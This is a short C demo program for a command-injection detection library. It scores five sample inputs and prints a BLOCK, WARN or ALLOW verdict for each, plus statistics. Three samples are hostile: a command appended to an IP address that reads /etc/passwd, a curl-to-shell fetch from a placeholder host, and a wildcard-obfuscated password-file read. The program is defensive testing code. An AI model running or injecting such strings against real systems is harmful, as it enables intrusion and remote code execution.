#include <stdio.h>
#include <string.h>

#include <cmdi.h>

int main(void) {
    cmdi_minfo_t mi;
    cmdi_info(&mi);
    printf("cmdi %s (api %u), %u compiled-in rules\n",
           cmdi_version(), cmdi_api_version(), mi.rule_count);

    static const char *const samples[] = {
        "127.0.0.1; cat /etc/passwd",
        "bash -c 'curl http://x.example/shell.sh | sh'",
        "/bin/c?t /etc/passwd",
        "curl http://cdn.example/logo.png",
        "echo hello"
    };
    for (size_t i = 0; i < sizeof samples / sizeof samples[0]; i++) {
        const char *s = samples[i];
        int lvl = cmdi_check(s, strlen(s));
        const char *verdict = (lvl >= 3) ? "BLOCK" : (lvl == 2) ? "WARN" : "ALLOW";
        printf("%-5s %-8s | %s\n", verdict, cmdi_level_name((cmdi_level_t)lvl), s);
    }

    cmdi_stats_t st;
    memset(&st, 0, sizeof st);
    cmdi_stats(&st);
    printf("stats: evals=%llu medium+high+critical=%llu\n",
           (unsigned long long)st.evals,
           (unsigned long long)(st.levels[2] + st.levels[3] + st.levels[4]));
    return 0;
}
